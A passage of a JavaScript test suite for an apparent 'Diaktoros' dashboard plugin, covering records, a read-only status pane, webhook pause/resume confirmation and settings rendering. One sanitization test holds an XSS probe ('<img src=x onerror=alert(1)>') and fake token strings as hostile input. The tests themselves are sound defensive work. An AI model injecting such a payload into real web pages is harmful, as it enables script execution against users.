  h.respond(d); h.queries.records = h.good(await h.options.records.queryFn()); h.render('page')
  const text = h.text(recordsRegion(h))
  assert.match(text, /update_behind · update_branch · #651 · reconciled · published/)
  assert.match(text, /reader · unknown · #651 · recorded · recorded/)
  h.dispose()
})

test('records: loop switching binds queries and removal never substitutes history', async () => {
  const h = await harness(); h.queries.records = h.good(recordsFixture())
  h.queries.loops = h.good({ loops: [{ id: 'fixture-loop' }, { id: 'other-loop' }] })
  h.queryFor(['diaktoros', 'records', 'fixture-loop'], h.good(recordsFixture()))
  h.render('page'); assert.match(h.text(recordsRegion(h)), /timeout/)
  h.buttons(h.tree()).find(b => b.props.children === 'other-loop').props.onClick()
  assert.equal(h.options.records.queryKey[2], 'other-loop')
  assert.doesNotMatch(h.text(recordsRegion(h)), /timeout/)
  assert.match(h.text(recordsRegion(h)), /loading/i)
  h.queries.loops = h.good({ loops: [{ id: 'fixture-loop' }] }); h.render('page')
  assert.equal(h.options.records.queryKey[2], 'other-loop')
  assert.doesNotMatch(h.text(recordsRegion(h)), /timeout/)
  h.dispose()
})

test('records: retry is executable only for a readable selected identity', async () => {
  // The Retry button must refetch the records query itself, for the selected loop —
  // not just anything that reports a call. Replace the generic refetch stub with
  // one that records the key it was reached through, so a different query (or a
  // refetch with the wrong loop) fails the assertion instead of passing silently.
  const refetched = []
  const h = await harness()
  // Retry is drawn for a failed read (here: cached data kept, latest read failed).
  h.queries.records = { ...h.fail(recordsFixture()), refetch: () => refetched.push([...h.options.records.queryKey]) }
  h.render('page')
  const retry = h.buttons(recordsRegion(h))[0]
  assert.equal(retry.props.children, 'Retry')
  retry.props.onClick()
  assert.deepEqual(refetched, [['diaktoros', 'records', 'fixture-loop']])
  assert.ok(!h.calls.some(call => call && call.queryKey), 'retry refetches the records query, it does not invalidate broadly')
  h.queries.loops = h.good({ loops: [{ id: 'other-loop' }] }); h.render('page')
  const before = h.calls.length
  for (const button of h.buttons(recordsRegion(h))) button.props.onClick?.()
  assert.equal(h.buttons(recordsRegion(h)).length, 0)
  assert.equal(h.calls.length, before)
  h.queries.loops = h.good({ loops: [{ id: 'fixture-loop', unreadable: true }] }); h.render('page')
  assert.equal(h.buttons(recordsRegion(h)).length, 0)
  assert.equal(h.options.records.enabled, false)
  h.dispose()
  const empty = await harness(); empty.queries.loops = empty.good({ loops: [] }); empty.render('page')
  assert.equal(empty.buttons(recordsRegion(empty)).length, 0)
  assert.equal(empty.calls.length, 0)
  empty.dispose()
})

test('records: observer and watchdog nested memory is validated and disclosed', async () => {
  const h = await harness(); h.render('page'); const d = recordsFixture()
  // The shared fixture is asserted equal to production projections of real writers in Python.
  h.respond(d); h.queries.records = h.good(await h.options.records.queryFn()); h.render('page')
  for (const re of [/Observer.*local feed/, /Recorded status: delivered/, /not independent proof of delivery/, /Watchdog.*local memory/, /not live running or health/, /Cooldown stamp/, /head_history/]) assert.match(h.text(recordsRegion(h)), re)
  for (const mutate of [x => { x.observer.items[0].status = 'sent' }, x => { x.observer.items[0].attempts = true }, x => { x.observer.items[0].issue = 'false' }, x => { x.watchdog.items[0].at = -1 }, x => { x.watchdog.items[1].observed_at = 'private' }, x => { x.watchdog.items[2].category = '/home/private' }, x => { x.watchdog.items[2].head7 = 'abcdefg' }, x => { x.observer = null }]) {
    const bad = structuredClone(d); mutate(bad); h.respond(bad)
    await assert.rejects(h.options.records.queryFn(), /Invalid records response/)
  }
  h.dispose()
})

// #646: exercise the registered pane without mounting the page or its action components.
const PANE = 'right-now-pane'
const nowKey = loop => ['diaktoros', 'now', loop]
const paneSelect = h => h.flatten(h.tree()).find(node => node.type === 'select')
const paneRuns = (pr = 646) => stalled([retrying({ pr, why: 'passive fixture row' })])
function assertPassivePane(h) {
  assert.equal(h.buttons(h.tree()).length, 0, 'no refresh, drawer, retry or action buttons')
  assert.equal(h.flatten(h.tree()).some(n => ['Dialog', 'ConfirmDialog', 'a'].includes(n.type)), false)
  assert.deepEqual([...new Set(h.queryReads.map(q => q.queryKey[1]))].sort(), ['loops', 'now'])
  assert.deepEqual(h.calls, [], 'no REST, refetch or invalidation from rendering/selection/expiry')
  for (const list of [h.notices, h.navigations, h.storageWrites, h.focusWrites(), h.actionCalls, h.hookCalls, h.retryCalls]) {
    assert.deepEqual(list, [])
  }
  assert.equal(h.store.size, 0)
}

test('pane: independent registration docks below workspace at a bounded height', async () => {
  const h = await harness()
  const registration = h.registrations.find(r => r.id === PANE)
  assert.ok(registration)
  assert.equal(registration.area, 'panes')
  assert.equal(registration.title, 'Diaktoros · Right now')
  assert.deepEqual(JSON.parse(JSON.stringify(registration.data)), {
    placement: 'bottom', dock: { pane: 'workspace', pos: 'bottom' }, height: '200px'
  })
  const tree = h.render(PANE)
  assert.match(h.text(tree), /Right now.*Read-only · fixture-loop/)
  const region = h.flatten(tree).find(n => n.props?.role === 'region')
  assert.equal(region.props['aria-label'], 'Diaktoros Right now')
  assert.equal(region.props.tabIndex, 0)
  assert.match(region.props.className, /min-h-0.*min-w-0.*overflow-y-auto/)
  assertPassivePane(h)
  h.dispose()
  assert.equal(h.timerCount(), 0)
  assert.equal(h.listenerCount(), 0)
})

test('pane: shares page now key, enabled, staleTime, interval and validated encoded query', async () => {
  const id = 'loop /?&'
  const h = await harness()
  h.queries.loops = h.good({ loops: [{ id }] })
  h.render(PANE)
  const paneQuery = h.options.now
  h.render('page')
  const pageQuery = h.options.now
  for (const query of [paneQuery, pageQuery]) {
    assert.equal(JSON.stringify(query.queryKey), JSON.stringify(nowKey(id)))
    assert.equal(query.enabled, true)
    assert.equal(query.staleTime, 30000)
    assert.equal(query.refetchInterval, 30000)
    h.respond({})
    await assert.rejects(query.queryFn(), /Invalid now response/)
    const data = paneRuns()
    h.respond(data)
    assert.equal(await query.queryFn(), data)
    assert.equal(h.calls.at(-1), '/now?loop=' + encodeURIComponent(id))
    h.respond({ runs: [], counts: { running: 1 }, available: false })
    await assert.rejects(query.queryFn(), /Invalid now response/)
  }
  h.unmount()
})

for (const scenario of ['loading', 'error', 'empty']) {
  test(`pane: ${scenario} discovery gates now and never leaks cached runs`, async () => {
    const h = await harness()
    h.queries.now = h.good(paneRuns())
    h.queries.loops = scenario === 'loading' ? h.loading() : scenario === 'error' ? h.fail(undefined) : h.good({ loops: [] })
    const text = h.text(h.render(PANE))
    assert.equal(h.options.now.enabled, false)
    assert.equal(h.options.now.queryKey[2], '')
    assert.doesNotMatch(text, /#646|No active or recent failed/)
    assert.match(text, scenario === 'loading' ? /Configured loops: loading/ : scenario === 'error' ? /Configured loops: no verified data available/ : /verified-empty.*No loops configured/)
    if (scenario !== 'empty') assert.doesNotMatch(text, /No loops configured|verified-empty/)
    assertPassivePane(h)
    h.unmount()
  })
}

test('pane: first loading/error, recovery, retained rows and timestamp are truthful and bounded', async () => {
  const h = await harness()
  h.queries.now = h.loading()
  assert.match(h.text(h.render(PANE)), /Right now: loading/)
  assert.doesNotMatch(h.text(h.tree()), /verified-empty|No active or recent failed|idle/)
  h.queries.now = { ...h.fail(undefined), error: new Error('/private/token ghp_secret') }
  assert.match(h.text(h.render(PANE)), /unavailable.*Backend read failed/)
  assert.doesNotMatch(h.text(h.tree()), /private\/token|ghp_secret|verified-empty|idle/)
  const data = paneRuns()
  h.queries.now = h.good(data)
  const stamp = new Date(h.queries.now.dataUpdatedAt).toLocaleString()
  assert.match(h.text(h.render(PANE)), /#646.*passive fixture row/)
  h.advance(10000)
  h.queries.now = { ...h.queries.now, isFetching: true }
  // A background refresh changes nothing on screen: same rows, same timestamp, no flicker.
  const refreshing = h.text(h.render(PANE))
  assert.match(refreshing, /#646/)
  assert.doesNotMatch(refreshing, /refreshing/)
  assert.ok(refreshing.includes('Last good read: ' + stamp))
  h.queries.now = { ...h.queries.now, isError: true, error: new Error('/private/token ghp_secret') }
  const text = h.text(h.render(PANE))
  assert.match(text, /stale.*showing last good data, not current status.*#646/)
  assert.ok(text.includes('Last good read: ' + stamp))
  assert.doesNotMatch(JSON.stringify(h.tree()), /private\/token|ghp_secret|No active or recent failed/)
  assertPassivePane(h)
  h.unmount()
  assert.equal(h.timerCount(), 0)
})

test('pane: verified empty differs from missing ledger and pending counts without rows', async () => {
  const h = await harness()
  h.queries.now = h.good({ runs: [], counts: {}, available: true })
  assert.match(h.text(h.render(PANE)), /verified-empty.*No active or recent failed/)
  h.queries.now = h.good({ runs: [], counts: {}, available: false })
  let text = h.text(h.render(PANE))
  assert.match(text, /unavailable.*No run ledger available.*unavailable, not zero/)
  assert.doesNotMatch(text, /verified-empty|idle|No active or recent failed/)
  h.queries.now = h.good({ runs: [], counts: { pending: 2, waiting: 3 }, available: true })
  text = h.text(h.render(PANE))
  assert.match(text, /2 pending · 3 retry-waiting/)
  assert.doesNotMatch(text, /verified-empty|idle|No active or recent failed/)
  assertPassivePane(h)
  h.unmount()
})

for (const allUnreadable of [false, true]) {
  test(`pane: ${allUnreadable ? 'all' : 'mixed'} unreadable loops are named and never selected`, async () => {
    const h = await harness()
    h.queries.loops = h.good({ loops: [UNREADABLE, ...(allUnreadable ? [] : [{ id: 'widgets' }])] })
    const text = h.text(h.render(PANE))
    assert.match(text, /typo · config unreadable: bad json/)
    assert.doesNotMatch(text, /No loops configured/)
    assert.equal(h.options.now.enabled, !allUnreadable)
    assert.equal(h.options.now.queryKey[2], allUnreadable ? '' : 'widgets')
    assert.equal(paneSelect(h), undefined, 'unreadable configuration is not an option')
    if (allUnreadable) assert.match(text, /No readable loop selected; run status is not read/)
    assertPassivePane(h)
    h.unmount()
  })
}

for (const disappearance of ['removed', 'unreadable']) test(`pane: switching and ${disappearance} selection never show another loop cache rows`, async () => {
  const h = await harness()
  h.queries.loops = h.good(TWO_LOOPS)
  h.queryFor(nowKey('widgets'), h.good(paneRuns(646)))
  h.render(PANE)
  assert.match(h.text(h.tree()), /#646/)
  paneSelect(h).props.onChange({ target: { value: 'gadgets' } })
  assert.equal(h.options.now.queryKey[2], 'gadgets')
  assert.match(h.text(h.tree()), /Right now: loading/)
  assert.doesNotMatch(h.text(h.tree()), /#646/)
  h.queryFor(nowKey('gadgets'), h.good(paneRuns(647)))
  h.render(PANE)
  assert.match(h.text(h.tree()), /#647/)
  assert.doesNotMatch(h.text(h.tree()), /#646/)
  h.queries.loops = h.good({ loops: [{ id: 'widgets' }, ...(disappearance === 'unreadable' ? [{ ...UNREADABLE, id: 'gadgets' }] : [])] })
  let text = h.text(h.render(PANE))
  assert.match(text, /gadgets · not read: selected loop is no longer readable or configured/)
  assert.doesNotMatch(text, /#646|#647/)
  assert.equal(h.options.now.enabled, false)
  assert.equal(h.options.now.queryKey[2], '')
  assert.equal(paneSelect(h).props.value, 'gadgets')
  paneSelect(h).props.onChange({ target: { value: 'widgets' } })
  text = h.text(h.tree())
  assert.match(text, /#646/)
  assert.doesNotMatch(text, /#647/)
  assertPassivePane(h)
  h.unmount()
})

for (const change of ['removed', 'unreadable', 'reordered']) test('pane: initial selection survives discovery ' + change, async () => {
  const h = await harness()
  h.queries.loops = h.good(TWO_LOOPS)
  h.queryFor(nowKey('widgets'), h.good(paneRuns(646)))
  h.queryFor(nowKey('gadgets'), h.good(paneRuns(647)))
  h.render(PANE)
  assert.match(h.text(h.tree()), /#646/)
  h.queries.loops = h.good({ loops: change === 'reordered' ? [...TWO_LOOPS.loops].reverse() :
    [{ id: 'gadgets' }, ...(change === 'unreadable' ? [{ ...UNREADABLE, id: 'widgets' }] : [])] })
  const text = h.text(h.render(PANE))
  assert.doesNotMatch(text, /#647/)
  if (change === 'reordered') assert.match(text, /#646/)
  else { assert.match(text, /widgets · not read/); assert.equal(h.options.now.enabled, false) }
  h.unmount()
})

for (const replacement of ['timestamp', 'identity']) {
  test(`pane: monotonic expiry and ${replacement} replacement re-arm without stale timer races`, async () => {
    const h = await harness()
    h.render(PANE)
    const oldTimers = h.pendingTimers()
    assert.ok(oldTimers.length > 0)
    h.advance(59999, -3600000)
    assert.match(h.text(h.tree()), /verified-empty.*No active or recent failed/)
    h.advance(1, 0)
    assert.match(h.text(h.tree()), /stale/)
    assert.doesNotMatch(h.text(h.tree()), /No active or recent failed/)
    h.moveWall(-3600000)
    h.render(PANE)
    assert.doesNotMatch(h.text(h.tree()), /verified-empty/)
    h.queries.loops = h.good(h.queries.loops.data)
    h.queries.now = replacement === 'timestamp' ? h.good(h.queries.now.data) : {
      ...h.queries.now, data: { runs: [], counts: {}, available: true }
    }
    h.render(PANE)
    oldTimers.forEach(fn => fn())
    assert.match(h.text(h.tree()), /verified-empty.*No active or recent failed/)
    h.advance(59999, 0)
    assert.match(h.text(h.tree()), /verified-empty/)
    h.advance(1, -60000)
    assert.doesNotMatch(h.text(h.tree()), /verified-empty|No active or recent failed/)
    assertPassivePane(h)
    h.dispose()
    assert.equal(h.timerCount(), 0)
    assert.equal(h.listenerCount(), 0)
  })
}

test('pane: cached discovery failure retains rows but discloses stale discovery and bounded errors', async () => {
  const h = await harness()
  h.queries.now = h.good(paneRuns())
  h.render(PANE)
  h.queries.loops = { ...h.fail(h.queries.loops.data), error: { code: 'INVALID_RESPONSE', message: 'private-secret' } }
  const text = h.text(h.render(PANE))
  assert.match(text, /Configured loops: showing last good data/)
  assert.match(text, /Backend response could not be verified/)
  assert.match(text, /#646/)
  assert.doesNotMatch(text, /private-secret/)
  for (const node of h.flatten(h.tree())) {
    if (typeof node === 'object') assert.doesNotMatch(node.props.title || '', /private-secret/)
  }
  assertPassivePane(h)
  h.unmount()
})

test('pane: pending old expiry cannot expire a newer shared-data read', async () => {
  const h = await harness()
  h.render(PANE)
  const oldTimers = h.pendingTimers()
  h.advance(30000)
  h.queries.now = h.good(h.queries.now.data)
  h.queries.loops = h.good(h.queries.loops.data)
  h.render(PANE)
  oldTimers.forEach(fn => fn())
  h.advance(30000, -3600000)
  assert.match(h.text(h.tree()), /verified-empty.*No active or recent failed/)
  h.advance(29999, 0)
  assert.match(h.text(h.tree()), /verified-empty/)
  h.advance(1, 0)
  assert.doesNotMatch(h.text(h.tree()), /verified-empty|No active or recent failed/)
  assertPassivePane(h)
  h.unmount()
  assert.equal(h.timerCount(), 0)
})

test('pane: unmount clears pending freshness timers without reads or side effects', async () => {
  const h = await harness()
  h.queries.now = h.good(paneRuns())
  h.render(PANE)
  assert.ok(h.timerCount() > 0)
  assertPassivePane(h)
  h.unmount()
  assert.equal(h.timerCount(), 0)
  h.advance(120000)
  assertPassivePane(h)
})

const hookButton = h => h.buttons(h.tree()).find(b => /^(Pause|Resume) webhook delivery$/.test(b.props.children))
const hookDialog = h => h.flatten(h.tree()).find(n => n.type === 'ConfirmDialog' && /webhook delivery/.test(n.props.title))
const hookView = (overrides = {}) => ({ loop: 'fixture-loop', repo: 'fixture/repo', state: 'armed', eligible: true, confirmation: 'opaque-snapshot', reason: '', read_at: 1800000000, ...overrides })

for (const [state, reason] of [
  ['unknown', 'Hook state could not be verified.'],
  ['unknown', 'Required loop hooks are missing.'],
  ['unknown', 'Loop hooks are mixed or not correctly wired; inspect them first.'],
  ['paused', 'Hooks are paused; repair hook wiring before resuming.'],
  ['paused', 'All loop hooks are paused.'],
  ['armed', 'All loop hooks are armed.'],
  ['armed', 'All loop hooks are active; repair hook wiring before resuming.'],
]) {
  test(`hooks: renders bounded ${state} reason: ${reason}`, async () => {
    const h = await harness(); h.render('page')
    h.respond(hookView({ state, reason, eligible: false, confirmation: null }))
    h.queries.hooks = h.good(await h.options.hooks.queryFn())
    h.render('page')
    assert.ok(h.text(h.tree()).includes('Loop fixture-loop · ' + state + ' · ' + reason))
    assert.equal(hookButton(h), undefined)
    h.unmount()
  })
}

for (const reason of ['/private/token.json ghp_SECRET', '<img src=x onerror=alert(1)>', 'Bearer SECRET', 'Unexpected transport failure']) {
  test(`hooks: unrecognized reason is sanitized before cache: ${reason}`, async () => {
    const h = await harness(); h.render('page')
    h.respond(hookView({ state: 'unknown', reason, eligible: false, confirmation: null }))
    const data = await h.options.hooks.queryFn()
    assert.equal(data.reason, 'Hook state could not be verified.')
    h.queries.hooks = h.good(data); h.render('page')
    assert.ok(!h.text(h.tree()).includes(reason))
    assert.ok(h.text(h.tree()).includes('unknown · Hook state could not be verified.'))
    h.unmount()
  })
}

test('hooks: armed miswired reason survives validation, Pause confirms, paused miswired cannot Resume', async () => {
  const h = await harness(); h.render('page')
  const armedReason = 'All loop hooks are active; repair hook wiring before resuming.'
  const pausedReason = 'Hooks are paused; repair hook wiring before resuming.'
  h.respond(hookView({ reason: armedReason }))
  const armed = await h.options.hooks.queryFn()
  assert.equal(armed.reason, armedReason)
  h.queries.hooks = h.good(armed); h.render('page')
  assert.ok(h.text(h.tree()).includes('armed · ' + armedReason))
  assert.equal(hookButton(h).props.children, 'Pause webhook delivery')
  const paused = hookView({ state: 'paused', eligible: false, confirmation: null, reason: pausedReason })
  h.hookResult(() => Promise.resolve({ ...paused, ok: true, answer: 'Paused and verified' }))
  hookButton(h).props.onClick()
  const dialog = hookDialog(h)
  assert.equal(dialog.props.title, 'Pause webhook delivery?')
  assert.equal(dialog.props.description, 'Pause webhook delivery for loop fixture-loop. Pausing stops GitHub webhook delivery, not in-flight turns. Paused hooks deliver no new events to queue. The sweeper may recover events even while paused. Resuming allows new webhook delivery; it does not restart completed turns.')
  await dialog.props.onConfirm()
  assert.equal(JSON.stringify(h.hookCalls), JSON.stringify([{ method: 'POST', body: { loop: 'fixture-loop', action: 'pause', confirmation: 'opaque-snapshot' } }]))
  assert.match(h.text(h.tree()), /Backend verified webhook delivery paused/)
  assert.equal(hookButton(h), undefined)
  h.respond(paused)
  const refreshed = await h.options.hooks.queryFn()
  assert.equal(refreshed.reason, pausedReason)
  h.queries.hooks = h.good(refreshed); h.render('page')
  assert.ok(h.text(h.tree()).includes('paused · ' + pausedReason))
  assert.equal(hookButton(h), undefined, 'repair is required before Resume can be offered')
  await dialog.props.onConfirm()
  assert.equal(h.hookCalls.length, 1, 'retained confirmation cannot resume paused miswired hooks')
  h.unmount()
})

for (const reason of ['All loop hooks are active; repair hook wiring before resuming. ', 'all loop hooks are active; repair hook wiring before resuming.', 'All loop hooks are active; repair hook wiring before resuming. /private/token']) {
  test(`hooks: reason allowlist rejects near-match: ${reason}`, async () => {
    const h = await harness(); h.render('page')
    h.respond(hookView({ reason }))
    assert.equal((await h.options.hooks.queryFn()).reason, 'Hook state could not be verified.')
    h.unmount()
  })
}

for (const state of ['armed', 'paused']) {
  test(`hooks: ${state} confirms exact payload, no optimistic state, duplicate confirm blocked`, async () => {
    const h = await harness()
    h.queries.hooks = h.good(hookView({ state }))
    let finish
    h.hookResult(() => new Promise(resolve => { finish = resolve }))
    h.render('page')
    hookButton(h).props.onClick()
    const dialog = hookDialog(h)
    assert.match(dialog.props.description, /loop fixture-loop/)
    assert.match(dialog.props.description, /not in-flight turns/)
    assert.match(dialog.props.description, /Paused hooks deliver no new events to queue/)
    assert.match(dialog.props.description, /sweeper may recover events/)
    assert.equal(h.hookCalls.length, 0)
    const first = dialog.props.onConfirm()
    await dialog.props.onConfirm()
    assert.equal(h.hookCalls.length, 1)
    const action = state === 'armed' ? 'pause' : 'resume'
    assert.equal(JSON.stringify(h.hookCalls[0]), JSON.stringify({ method: 'POST', body: { loop: 'fixture-loop', action, confirmation: 'opaque-snapshot' } }))
    assert.doesNotMatch(h.text(h.tree()), /Backend verified webhook delivery/)
    finish(hookView({ state: action === 'pause' ? 'paused' : 'armed', ok: true, answer: 'Verified by host' }))
    await first
    assert.match(h.text(h.tree()), /Backend verified webhook delivery/)
    assert.equal(h.queries.hooks.data.state, state, 'does not optimistically change cached status')
    assert.equal(hookButton(h), undefined, 'consumed read cannot authorize another write')
    assert.ok(h.calls.some(c => c?.queryKey?.[1] === 'hooks'))
    h.queries.hooks = h.good(hookView({ state: action === 'pause' ? 'paused' : 'armed', confirmation: 'new-snapshot' }))
    h.render('page')
    assert.ok(hookButton(h))
    assert.equal(h.buttons(h.tree()).some(b => /merge/i.test(String(b.props.children))), false)
  })
  test(`hooks: ${state} cancel and retained confirm handler send nothing`, async () => {
    const h = await harness(); h.queries.hooks = h.good(hookView({ state })); h.render('page')
    hookButton(h).props.onClick(); const d = hookDialog(h)
    d.props.onClose(); await d.props.onConfirm()
    assert.equal(hookDialog(h), undefined); assert.equal(h.hookCalls.length, 0)
  })
}

for (const scenario of ['loading', 'first-error', 'cached-error', 'refreshing', 'stale', 'no-timestamp', 'unknown', 'ineligible', 'discovery-error', 'discovery-refresh']) {
  test(`hooks: ${scenario} never exposes a mutation`, async () => {
    const h = await harness(); const data = hookView()
    if (scenario === 'loading') h.queries.hooks = h.loading()
    if (scenario === 'first-error') h.queries.hooks = h.fail(undefined)
    if (scenario === 'cached-error') h.queries.hooks = h.fail(data)
    if (scenario === 'refreshing') h.queries.hooks = { ...h.good(data), isFetching: true }
    if (scenario === 'stale') h.queries.hooks = { ...h.good(data), dataUpdatedAt: 1799999940000 }
    if (scenario === 'no-timestamp') h.queries.hooks = { ...h.good(data), dataUpdatedAt: 0 }
    if (scenario === 'unknown') h.queries.hooks = h.good(hookView({ state: 'unknown', eligible: false, confirmation: null }))
    if (scenario === 'ineligible') h.queries.hooks = h.good(hookView({ eligible: false, confirmation: null }))
    if (scenario === 'discovery-error') h.queries.loops = h.fail(h.queries.loops.data)
    if (scenario === 'discovery-refresh') h.queries.loops.isFetching = true
    h.render('page')
    // A background re-read keeps the shown control (no layout jump) but disabled; every
    // other unverified state draws none. Either way a click opens nothing and writes nothing.
    const shown = hookButton(h)
    if (scenario === 'refreshing' || scenario === 'discovery-refresh') {
      assert.equal(shown.props.disabled, true)
      shown.props.onClick(); assert.equal(hookDialog(h), undefined)
    } else assert.equal(shown, undefined)
    assert.equal(h.hookCalls.length, 0)
    if (scenario === 'unknown') assert.match(h.text(h.tree()), /Loop fixture-loop · unknown/)
  })
}

for (const changed of ['time', 'identity', 'timestamp', 'refreshing', 'error', 'loop', 'unmount']) {
  test(`hooks: confirmation is refused after ${changed}`, async () => {
    const h = await harness(); h.queries.loops = h.good({ loops: [{ id: 'fixture-loop' }, { id: 'other-loop' }] }); h.render('page')
    hookButton(h).props.onClick(); const confirm = hookDialog(h).props.onConfirm
    if (changed === 'time') h.advance(60000, -3600000)
    if (changed === 'identity') h.queries.hooks = h.good(hookView({ confirmation: 'replacement' }))
    if (changed === 'timestamp') h.queries.hooks = { ...h.queries.hooks, dataUpdatedAt: 1800000000001 }
    if (changed === 'refreshing') h.queries.hooks.isFetching = true
    if (changed === 'error') h.queries.hooks = h.fail(h.queries.hooks.data)
    if (changed === 'loop') h.buttons(h.tree()).find(b => b.props.children === 'other-loop').props.onClick()
    if (changed === 'unmount') h.unmount(); else h.render('page')
    await confirm(); assert.equal(h.hookCalls.length, 0)
  })
}

for (const scenario of ['409', '422', 'network', 'malformed', 'false', 'unknown', 'wrong-state']) {
  test(`hooks: ${scenario} write failure is bounded and requires a new read`, async () => {
    const h = await harness()
    h.hookResult(() => {
      if (['409', '422', 'network'].includes(scenario)) return Promise.reject(new Error(scenario + ': {"detail":"/private/token ghp_secret"}'))
      return Promise.resolve(scenario === 'malformed' ? {} : hookView({ ok: scenario !== 'false', answer: 'host answer', state: scenario === 'unknown' ? 'unknown' : scenario === 'wrong-state' ? 'armed' : 'paused', eligible: scenario !== 'unknown', confirmation: scenario === 'unknown' ? null : 'opaque' }))
    })
    h.render('page'); hookButton(h).props.onClick(); await hookDialog(h).props.onConfirm()
    assert.doesNotMatch(h.text(h.tree()), /Backend verified webhook delivery|private\/token|ghp_secret/)
    if (scenario === '409' || scenario === '422') assert.match(h.text(h.tree()), new RegExp('HTTP ' + scenario))
    assert.equal(hookButton(h), undefined)
    assert.equal(hookDialog(h), undefined)
  })
}

test('hooks: old dialog cannot confirm or cancel a replacement confirmation', async () => {
  const h = await harness(); h.render('page'); hookButton(h).props.onClick(); const old = hookDialog(h)
  old.props.onClose(); hookButton(h).props.onClick(); const replacement = hookDialog(h)
  await old.props.onConfirm(); old.props.onClose()
  assert.equal(h.hookCalls.length, 0); assert.equal(hookDialog(h).props.description, replacement.props.description)
  replacement.props.onClose()
})

test('hooks: late write response after loop switch never appears in another loop', async () => {
  const h = await harness(); h.queries.loops = h.good({ loops: [{ id: 'fixture-loop' }, { id: 'other-loop' }] })
  let finish; h.hookResult(() => new Promise(resolve => { finish = resolve }))
  h.render('page'); hookButton(h).props.onClick(); const task = hookDialog(h).props.onConfirm()
  h.buttons(h.tree()).find(b => b.props.children === 'other-loop').props.onClick()
  finish(hookView({ ok: true, state: 'paused', answer: 'Verified' })); await task
  assert.doesNotMatch(h.text(h.tree()), /Backend verified webhook delivery/)
})

test('hooks: malformed POST identities, status and answer fields never produce verified success', async () => {
  const mutations = [d => { d.loop = 'other-loop' }, d => { d.ok = 'yes' }, d => { delete d.ok }, d => { d.answer = '' }, d => { d.answer = null }, d => { d.answer = 'x'.repeat(401) }, d => { d.answer = 'bad\nanswer' }, d => { d.state = 'missing' }, d => { d.read_at = Infinity }, d => { d.confirmation = 7 }, d => { d.eligible = 'yes' }, d => { d.reason = null }, d => { d.repo = null }]
  for (const mutate of mutations) {
    const h = await harness(); const data = hookView({ ok: true, answer: 'Verified', state: 'paused' }); mutate(data)
    h.hookResult(() => Promise.resolve(data)); h.render('page'); hookButton(h).props.onClick()
    await hookDialog(h).props.onConfirm()
    assert.match(h.text(h.tree()), /hook answer could not be verified/)
    assert.doesNotMatch(h.text(h.tree()), /Backend verified webhook delivery/)
    assert.equal(hookButton(h), undefined)
  }
})

test('hooks: selected loop is encoded in GET and refresh-error recovery needs verified read', async () => {
  const h = await harness(); const id = 'loop /?&'
  h.queries.loops = h.good({ loops: [{ id }] }); h.queries.hooks = h.fail(undefined)
  h.render('page'); assert.equal(hookButton(h), undefined)
  h.respond(hookView({ loop: id })); const data = await h.options.hooks.queryFn()
  assert.equal(h.calls.at(-1), '/hooks?loop=' + encodeURIComponent(id))
  h.queries.hooks = h.good(data); h.render('page'); assert.ok(hookButton(h))
})

test('hooks: GET validates all fields before cache and scopes encoded loop', async () => {
  const h = await harness(); h.render('page')
  const mutations = [d => { d.loop = 'other' }, d => { d.repo = null }, d => { d.state = 'missing' }, d => { d.eligible = 'true' }, d => { d.reason = null }, d => { d.reason = 'x'.repeat(401) }, d => { d.confirmation = '' }, d => { d.confirmation = 1 }, d => { d.confirmation = null }, d => { d.read_at = NaN }, d => { d.read_at = -1 }, d => { d.state = 'unknown' }, d => { delete d.read_at }]
  for (const mutate of mutations) {
    const data = hookView(); mutate(data); h.respond(data)
    await assert.rejects(h.options.hooks.queryFn(), /Invalid hooks response/)
  }
  for (const data of [null, [], hookView({ state: 'unknown', eligible: true, confirmation: null })]) {
    h.respond(data); await assert.rejects(h.options.hooks.queryFn(), /Invalid hooks response/)
  }
  for (const data of [hookView(), hookView({ state: 'paused' }), hookView({ state: 'unknown', eligible: false, confirmation: null })]) {
    h.respond(data); assert.equal((await h.options.hooks.queryFn()).state, data.state)
  }
  assert.equal(h.calls.at(-1), '/hooks?loop=fixture-loop')
})

test('hooks: expired read stays expired across clock rollback and fresh replacement restores controls', async () => {
  const h = await harness(); h.render('page'); assert.ok(hookButton(h))
  h.advance(59999, -3600000); assert.ok(hookButton(h))
  h.advance(1, 0); assert.equal(hookButton(h), undefined)
  h.moveWall(-3600000); h.render('page'); assert.equal(hookButton(h), undefined)
  h.queries.hooks = h.good(hookView()); h.queries.loops = h.good(h.queries.loops.data)
  h.render('page'); assert.ok(hookButton(h)); h.unmount(); assert.equal(h.timerCount(), 0)
})

test('settings: production projection renders every schema field and dynamically added unknown type', async () => {
  const h = await harness()
  let text = h.text(h.render('page'))
  for (const [key, spec] of Object.entries(settingsFixture.plugin.schema)) {
    assert.ok(text.includes(key), key)
    assert.ok(text.includes(spec.label), spec.label)
    assert.ok(text.includes(spec.description), key + ' description')
  }
  assert.match(text, /Read-only.*Capabilities/)
  assert.match(text, /Existing loops · effective settings/)
  assert.match(text, /shadow/)
  assert.match(text, /Set in plugin form/)
  assert.match(text, /Effective plugin value 4 Source Set in plugin form Schema default \(reference\) 3/)
  assert.match(text, /shadow_profile/)
  assert.match(text, /shadow_every/)
  assert.match(text, /Omitted settings, including shadow activation, are not reported as off/)
  for (const seat of Object.values(settingsFixture.loops[0].seats)) {
    assert.ok(text.includes('turn_budget_s ' + seat.turn_budget_s))
    assert.ok(text.includes('max_steps ' + seat.max_steps))
  }
  assert.match(text, /Schema default/)
  const data = structuredClone(settingsFixture)
  data.plugin.schema.future_field = { label: 'Future setting', type: 'future', default: { secret: 'do-not-show' }, description: 'Added without page edits' }
  data.plugin.values.future_field = { secret: 'do-not-show' }
  data.plugin.sources.future_field = 'default'
  h.respond(data)
  const validated = await h.options.settings.queryFn()
  h.queries.settings = h.good(validated)
  text = h.text(h.render('page'))
  assert.match(text, /future_field.*Added without page edits.*Unsupported structured value/)
  assert.doesNotMatch(text, /do-not-show/)
  assert.equal(h.calls.at(-1), '/settings')
})

test('settings: unavailable store is reference only, loop error isolated and reasons are never rendered', async () => {
  const h = await harness()
  const data = structuredClone(settingsFixture)
  data.plugin.available = false
  data.plugin.reason = 'credential-is-private'
  data.loops.push({ id: 'broken-loop', repo: '', base: '', error: true, reason: 'credential-is-private', seats: {}, flags: {} })
  h.respond(data)
  h.render('page')
  h.queries.settings = h.good(await h.options.settings.queryFn())
  const text = h.text(h.render('page'))
  assert.match(text, /Settings store unavailable.*reference only/)
  assert.match(text, /Effective plugin value unavailable Not verified/)
  assert.match(text, /alpha.*review-route/)
  assert.match(text, /broken-loop.*Loop settings unavailable/)
  assert.doesNotMatch(text, /credential-is-private|Set in plugin form/)
})

